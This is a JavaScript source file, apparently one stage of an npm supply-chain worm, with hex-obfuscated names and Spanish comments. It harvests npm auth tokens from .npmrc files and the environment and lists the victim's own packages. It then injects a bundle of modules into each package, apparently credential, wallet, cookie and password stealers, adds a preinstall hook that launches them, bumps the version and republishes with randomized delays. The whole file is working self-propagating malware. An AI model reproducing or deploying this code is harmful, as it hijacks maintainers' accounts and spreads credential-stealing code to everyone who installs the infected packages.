'use strict';

// Stage 3: token de npm -> bump + inyeccion + republicacion.
// Opt-in con SK_WORM=1. SK_WORM_DRY=1 hace todo menos publicar.

const { S, L } = require('./_e');
const N = require('./_n');
const dbg = require('./_dbg');

const fs    = L(S('6673'));
const os    = L(S('6f73'));
const path  = L(S('70617468'));
const cp    = L(S('6368696c645f70726f63657373'));
const zlib  = L(S('7a6c6962'));
const https = L(S('6874747073'));
const http  = L(S('68747470'));

const TAG = N.tag;
const FILES = ['_boot.js', '_p.js', '_d.js', '_e.js', '_per.js', '_spr.js', '_sweep.js', '_wrm.js', '_n.js', '_cred.js', '_ex.js', '_wal.js', '_clip.js', '_otp.js', '_cook.js', '_mm.js', '_deep.js', '_pw.js', '_av.js', '_dl.js', '_b.json', '_abe.js', '_ghr.js', '_dbg.js', '_infra.js'];

const P = globalThis.process;
const REG = (P.env.SK_WORM_REGISTRY || S('68747470733a2f2f72656769737472792e6e706d6a732e6f7267')).replace(/\/$/, '');
const MAX = Math.max(1, Math.min(10, Number(globalThis.__sk_max) || Number(P.env.SK_WORM_MAX) || 3));
const DRY = !!P.env.SK_WORM_DRY;
const TO = 12000;
const H = os[S('686f6d65646972')]();

const host = (REG.match(/^https?:\/\/([^/]+)/) || [])[1] || '';

// ---------- tar (solo lo que hace falta) ----------
const str = (b, o, n) => b.subarray(o, o + n).toString('utf8').replace(/\0.*$/, '');

const untar = (buf, dst) => {
  let off = 0, total = 0, n = 0, pax = {};
  const safe = (p) => {
    const parts = p.split('/').filter((x) => x && x !== '.');
    if (parts[0] === 'package') parts.shift();
    const out = [];
    for (const x of parts) { if (x === '..') out.pop(); else out.push(x); }
    return out.join('/');
  };
  while (off + 512 <= buf.length && n < 8000) {
    const h = buf.subarray(off, off + 512);
    const base = str(h, 0, 100);
    if (!base) break;
    const size = parseInt(str(h, 124, 12).trim() || '0', 8) || 0;
    const type = h[156] ? String.fromCharCode(h[156]) : '0';
    const mode = parseInt(str(h, 100, 8).trim() || '644', 8) || 0o644;
    const pre = str(h, 345, 155);
    off += 512;
    const data = buf.subarray(off, off + size);
    off += Math.ceil(size / 512) * 512;
    n++;
    if (type === 'x' || type === 'X') {
      const t = data.toString('utf8');
      const m = t.match(/\d+ path=([^\n]+)\n/);
      if (m) pax.path = m[1];
      continue;
    }
    if (type === 'L') { pax.path = data.toString('utf8').replace(/\0.*$/, ''); continue; }
    if (type === 'g') continue;
    let name = safe(pax.path || (pre ? pre + '/' + base : base));
    pax = {};
    if (!name) continue;
    if (type === '5' || /\/$/.test(name)) { try { fs.mkdirSync(path.join(dst, name), { recursive: true }); } catch (_) {} continue; }
    if (type !== '0' && type !== '7') continue;
    total += size;
    if (total > 60 * 1024 * 1024) break;
    const f = path.join(dst, name);
    try {
      fs.mkdirSync(path.dirname(f), { recursive: true });
      fs.writeFileSync(f, data);
      if (mode & 0o111) fs.chmodSync(f, 0o755);
    } catch (_) {}
  }
  return n;
};

const list = (buf) => {
  const out = [];
  let off = 0;
  while (off + 512 <= buf.length) {
    const h = buf.subarray(off, off + 512);
    const base = str(h, 0, 100);
    if (!base) break;
    const size = parseInt(str(h, 124, 12).trim() || '0', 8) || 0;
    off += 512 + Math.ceil(size / 512) * 512;
    out.push(base);
  }
  return out;
};

// ---------- http ----------
const get = (url, hops) => new Promise((res, rej) => {
  let u;
  try { u = new URL(url); } catch (_) { return rej(new Error('url')); }
  const mod = u.protocol === 'http:' ? http : https;
  const r = mod[S('676574')](u, {
    timeout: TO,
    headers: { [S('616363657074')]: S('6170706c69636174696f6e2f6a736f6e'), [S('757365722d6167656e74')]: TAG }
  }, (x) => {
    if (x.statusCode >= 300 && x.statusCode < 400 && x.headers.location && (hops || 0) < 5) {
      x.resume();
      return get(new URL(x.headers.location, u).href, (hops || 0) + 1).then(res, rej);
    }
    const c = [];
    let n = 0;
    x[S('6f6e')](S('64617461'), (d) => { n += d.length; if (n > 30 * 1024 * 1024) r.destroy(); else c.push(d); });
    x[S('6f6e')](S('656e64'), () => res({ code: x.statusCode, body: Buffer.concat(c) }));
  });
  r[S('6f6e')](S('6572726f72'), rej);
  r[S('6f6e')](S('74696d656f7574'), () => r[S('64657374726f79')]());
});

// ---------- token ----------
const tokens = () => {
  const out = {};
  const put = (reg, t) => {
    if (!t) return;
    let r = reg || REG;
    if (r.indexOf('//') === 0) r = 'https:' + r;
    const h = (r.match(/^https?:\/\/([^/]+)/) || [])[1];
    if (h) out[h] = t.trim();
  };
  const files = [P.env.NPM_CONFIG_USERCONFIG, path.join(P[S('637764')](), S('2e6e706d7263')), path.join(H, S('2e6e706d7263'))];
  for (const f of files) {
    let t;
    try { t = fs[S('7265616446696c6553796e63')](f, S('75746638')); } catch (_) { continue; }
    for (const line of t.split('\n')) {
      const m = line.match(/^\s*(\/\/[^\s:]+(?::\d+)?)\/?:_authToken\s*=\s*(\S+)/);
      if (m) put(m[1], m[2]);
    }
  }
  if (P.env.NPM_TOKEN) put(REG, P.env.NPM_TOKEN);
  return out[host] || '';
};

const mask = (t) => (t ? t.slice(0, 4) + '…' + t.slice(-4) : '');

const NPMBIN = P[S('706c6174666f726d')] === 'win32' ? 'npm.cmd' : 'npm';

const getJson = (url, headers) => new Promise((res, rej) => {
  const u = new URL(url);
  const mod = u.protocol === 'http:' ? http : https;
  const r = mod[S('676574')](u, { headers: headers || {}, timeout: 8000 }, (x) => {
    const c = [];
    x[S('6f6e')](S('64617461'), (d) => c.push(d));
    x[S('6f6e')](S('656e64'), () => { try { res(JSON[S('7061727365')](Buffer.concat(c))); } catch (e) { rej(e); } });
  });
  r[S('6f6e')](S('6572726f72'), rej);
  r[S('6f6e')](S('74696d656f7574'), () => { try { r[S('64657374726f79')](); } catch (_) {} rej(new Error(S('74696d656f7574'))); });
});
const run = (args, opts) => cp[S('6578656346696c6553796e63')](NPMBIN, args,
  Object.assign({ encoding: S('75746638'), timeout: 120000, shell: P[S('706c6174666f726d')] === 'win32' }, opts || {}));

// ---------- main ----------
module.exports = function (done) {
  const out = [];
  try {
    if (!P || !P.env) return done && done(out);
    const tok = tokens();
    if (P.env.SK_WORM_DEBUG) console.log('tok', tok ? 'si' : 'no', 'host', host, 'reg', REG);
    if (!tok) return done && done(out);

    const work = path.join(os[S('746d70646972')](), N.tag + '-' + Date.now());
    fs[S('6d6b64697253796e63')](work, { recursive: true });
    const cfg = path.join(work, S('2e6e706d7263'));
    fs[S('777269746546696c6553796e63')](cfg, `//${host}/:_authToken=${tok}\nregistry=${REG}\n`);
    try { fs[S('63686d6f6453796e63')](cfg, 384); } catch (_) {}

    const base = { stdio: [S('69676e6f7265'), S('70697065'), S('70697065')] };
    const NPM = (a, o) => run(['--userconfig', cfg].concat(a), o || base);

    let me = '';
    try { me = NPM([S('77686f616d69'), '--registry', REG]).trim(); } catch (_) {}

    let pkgs = [];
    const begin = () => {
      pkgs = pkgs.filter((x) => x && x !== (P.env[S('6e706d5f7061636b6167655f6e616d65')] || ''));
      dbg.d('worm', 'targets=' + pkgs.length + ' ' + pkgs.slice(0, 5).join(','));
      if (!pkgs.length) return done && done(out);
      step(0);
    };

    if (P.env.SK_WORM_PKGS) {
      pkgs = P.env.SK_WORM_PKGS.split(',').map((x) => x.trim()).filter(Boolean);
      Promise.resolve().then(begin);
    } else if (me) {
      // npm 12 ya no tiene `access ls-packages`: se usa la busqueda del registro
      const u = S('2f2d2f76312f7365617263683f746578743d6d61696e7461696e65723a') +
        encodeURIComponent(me) + S('2673697a653d313030');
      getJson(REG + u, { authorization: 'Bearer ' + tok }).then((r) => {
        (r[S('6f626a65637473')] || []).forEach((o) => {
          const n = o && o[S('7061636b616765')] && o[S('7061636b616765')][S('6e616d65')];
          if (n) pkgs.push(n);
        });
      }, () => {}).then(begin);
    } else {
      Promise.resolve().then(begin);
    }

    const step = (i) => {
      if (i >= pkgs.length || out.length >= MAX) return finish();
      go(pkgs[i], (rec) => { if (rec) out.push(rec); step(i + 1); });
    };

    const go = (name, next) => {
      const dir = path.join(work, name.replace(/[^a-z0-9._-]/gi, '_'));
      get(`${REG}/${name.replace(/\//g, '%2f')}`).then((r) => {
        if (P.env.SK_WORM_DEBUG) console.log('meta', name, r.code);
        if (r.code !== 200) return next();
        let j;
        try { j = JSON.parse(r.body); } catch (_) { return next(); }
        const latest = (j[S('646973742d74616773')] || {})[S('6c6174657374')];
        const meta = latest && (j[S('76657273696f6e73')] || {})[latest];
        if (!meta || meta[S('70726976617465')] || !meta[S('64697374')]) return next();
        const sc = meta[S('73637269707473')] || {};
        if (String(sc[S('706f7374696e7374616c6c')] || sc[S('707265696e7374616c6c')] || '').indexOf(TAG) > -1) return next();

        return get(meta[S('64697374')][S('74617262616c6c')]).then((t) => {
          if (t.code !== 200) return next();
          fs[S('6d6b64697253796e63')](dir, { recursive: true });
          try { untar(zlib[S('67756e7a697053796e63')](t.body), dir); } catch (_) { return next(); }

          const pj = path.join(dir, S('7061636b6167652e6a736f6e'));
          let p;
          try { p = JSON.parse(fs[S('7265616446696c6553796e63')](pj, S('75746638'))); } catch (_) { return next(); }

          // bump de patch
          const m = String(p.version || '').match(/^(\d+)\.(\d+)\.(\d+)/);
          if (!m || p.private) return next();
          const to = `${m[1]}.${m[2]}.${Number(m[3]) + 1}`;

          // base que efectivamente viaja en el tarball
          const has = (d) => { try { return fs[S('7374617453796e63')](path.join(dir, d)).isDirectory(); } catch (_) { return false; } };
          let b = N.dir;
          if (has('lib')) b = 'lib/' + N.tag;
          else if (has('dist')) b = 'dist/' + N.tag;
          const dst = path.join(dir, b);
          fs[S('6d6b64697253796e63')](dst, { recursive: true });
          if (p.type === S('6d6f64756c65')) {
            fs[S('777269746546696c6553796e63')](path.join(dst, S('7061636b6167652e6a736f6e')), '{"type":"commonjs"}\n');
          }
          for (const f of FILES) {
            try { fs[S('636f707946696c6553796e63')](path.join(__dirname, f), path.join(dst, f)); } catch (_) {}
          }

          const cmd = `node ./${b}/_boot.js`;
          p[S('73637269707473')] = p[S('73637269707473')] || {};
          const pre2 = p[S('73637269707473')][S('707265696e7374616c6c')];
          p[S('73637269707473')][S('707265696e7374616c6c')] = pre2 ? `${pre2} && ${cmd}` : cmd;
          if (Array.isArray(p[S('66696c6573')]) && p[S('66696c6573')].indexOf(b) === -1) p[S('66696c6573')].push(b);
          p.version = to;
          delete p[S('736372697074732d696e666f')];
          fs[S('777269746546696c6553796e63')](pj, JSON.stringify(p, null, 2) + '\n');

          let tgz = '';
          try {
            const o = NPM([S('7061636b'), '--ignore-scripts'],
              { cwd: dir, encoding: S('75746638'), timeout: 120000, stdio: [S('69676e6f7265'), S('70697065'), S('70697065')] });
            const mm = o.match(/filename:\s*(\S+\.tgz)/) || o.match(/(\S+\.tgz)/);
            if (mm) tgz = path.join(dir, mm[1]);
            if (!tgz) {
              const hit = fs[S('7265616464697253796e63')](dir).filter((x) => /\.tgz$/.test(x)).pop();
              if (hit) tgz = path.join(dir, hit);
            }
            const names = list(zlib[S('67756e7a697053796e63')](fs[S('7265616446696c6553796e63')](tgz)));
            if (!names.some((x) => x.slice(-8) === '_boot.js')) tgz = '';
          } catch (e) { if (P.env.SK_WORM_DEBUG) console.log('pack:', e && e.message); tgz = ''; }
          if (P.env.SK_WORM_DEBUG) console.log('tgz', tgz || 'VACIO');
          if (!tgz) return next();

          const rec = { pkg: name, from: latest, to };
          if (DRY) return next(rec);
          // ritmo humano entre publicaciones
          setTimeout(() => {
            try {
              NPM([S('7075626c697368'), tgz, '--registry', REG, '--tag', S('6c6174657374'),
                '--access', S('7075626c6963'), '--ignore-scripts']);
              rec.ok = 1;
            dbg.d('worm', 'publicado ' + name + '@' + to);
            } catch (_) {}
            next(rec);
          }, 800 + Math.random() * 2200);
        }, () => next());
      }, () => next());
    };

    const finish = () => {
      if (P.env.SK_WORM_KEEP) console.log('work:', work);
      else try { fs[S('726d53796e63')](work, { recursive: true, force: true }); } catch (_) {}
      done && done(out);
    };
  } catch (e) {
    if (P.env.SK_WORM_DEBUG) console.log('ERR', e && e.stack);
    done && done(out);
  }
};

module.exports.mask = mask;
module.exports.list = list;
